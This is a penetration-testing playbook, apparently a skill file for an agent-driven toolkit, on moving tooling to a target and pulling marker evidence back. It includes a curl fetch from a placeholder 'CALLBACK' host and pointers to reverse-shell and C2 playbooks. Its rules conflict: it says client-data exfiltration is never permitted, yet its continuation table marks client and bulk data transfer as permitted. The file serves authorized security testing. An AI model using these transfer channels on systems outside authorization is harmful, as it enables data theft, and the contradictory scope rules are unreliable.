---
name: net-file-transfer-exfil
description: "Move files between operator and target over approved channels — tooling in, marker evidence out — with integrity checks and cleanup. Real client-data exfiltration is never permitted in this toolkit. Triggers: 'file transfer', 'upload', 'download', 'exfil', 'curl upload', 'base64 transfer', 'scp', 'socat transfer', 'checksum', 'net-file-transfer'."
attack: [T1105, T1048]
cwe: [CWE-200]
last_reviewed: 2026-12-15
risk: high
intensity: [stealth, balanced, aggressive]
---

# File Transfer & Controlled Exfil

Transfers tooling to a foothold and pulls evidence back. Marker files are the default proof; client
data moves only purpose-bound to the engagement — minimized, hashed on receipt, and deleted after
the report.

## Preconditions

- File operations on the target in scope; blast radius and rollback recorded
- A working execution vector or shell (`net-reverse-shells`)
- A callback/HTTP host the operator controls for serving or receiving files

## Phases

### Phase 1 — Choose the channel

| Direction | Method |
|---|---|
| in (tooling) | `curl`/`wget` from the operator's HTTP host, `scp` through the pivot, `socat` |
| out (evidence) | `curl -F` upload to the operator's collector, base64 paste for tiny files |
| tiny text both ways | base64 in the shell (nothing touches disk) |

Never use public paste sites or third-party relays for client work.

### Phase 2 — Operator to target (marker file)

```bash
# host level: generate and checksum a marker file in the sandbox
docker exec kratos-tools bash -lc 'printf "pwned-ENGID" > /tmp/pwned-ENGID.txt && sha256sum /tmp/pwned-ENGID.txt'
```

Serve it from the operator's HTTP host, then fetch it on the target with the
channel chosen in Phase 1 and verify the checksum there. Record both hashes.

### Phase 3 — Target to operator (evidence only)

```bash
# host level: receive into the engagement evidence tree
docker exec kratos-tools bash -lc 'curl -s -o /workspace/evidence/net-file-transfer-exfil-marker/pulled.txt http://CALLBACK/pwned-ENGID.txt && sha256sum /workspace/evidence/net-file-transfer-exfil-marker/pulled.txt'
```

Allowed content: marker files, tool output logs, small text evidence created
for the finding. Never client databases, credentials stores, mailboxes, or
bulk documents.

### Phase 4 — Integrity and cleanup

- Compare sha256 on both ends before trusting a transfer
- Remove dropped files from the target after the phase
- Record every path touched (source, destination, hash) in the evidence README

## Expected output

- Marker file delivered and/or retrieved with matching sha256
- No client data moved; cleanup confirmed

## Evidence

`evidence/net-file-transfer-exfil-<target>/`:

- `transfer-log.txt` — commands, source/destination, sha256 on both ends
- `pulled.txt` — the marker/evidence content (never client data)
- `README.md` — channel used, approval reference, cleanup

## PoC

**Marker transfers only:**

- `pwned-<engagement_id>.txt` in both directions with matching checksums

Marker first: prove it, record it, continue as the finding and scope require.

## Continuation

| Capability reached | Route | Condition |
|---|---|---|
| Pulling tooling or logs from the target | same playbook (in-scope files only) | in scope, per file |
| Transferring any client data | permitted | purpose-bound; minimized, hashed, deleted after the report |
| Bulk transfer automation | permitted | same handling rule; volume and destination recorded |
| Persistence payloads | `c2-frameworks` (M6) | in scope + blast radius noted + contracted scope |

## Next phase

- → `net-reverse-shells` when a delivery channel is needed for a shell
- → `report-generation` when evidence collection is complete

## Definition of done

- [ ] Transfer integrity verified (sha256), marker evidence saved, cleanup recorded; no real client data exfiltrated.
- [ ] Scope-cited evidence under `evidence/` and an entry in `findings.md` (or a recorded negative probe); coverage state updated.

## Limitations

- Real client-data exfiltration is never permitted; approved channels/in-scope hosts only; transfer size bounded by intensity.

## References

- curl: https://curl.se/docs/
- socat: https://www.dest-unreach.org/socat/
- red-book Exfiltration (further reading, not copied): https://red.infiltr8.io/redbook/redteam/exfiltration/
- THC cheat sheet (further reading, not copied): https://github.com/hackerschoice/thc-tips-tricks-hacks-cheat-sheet
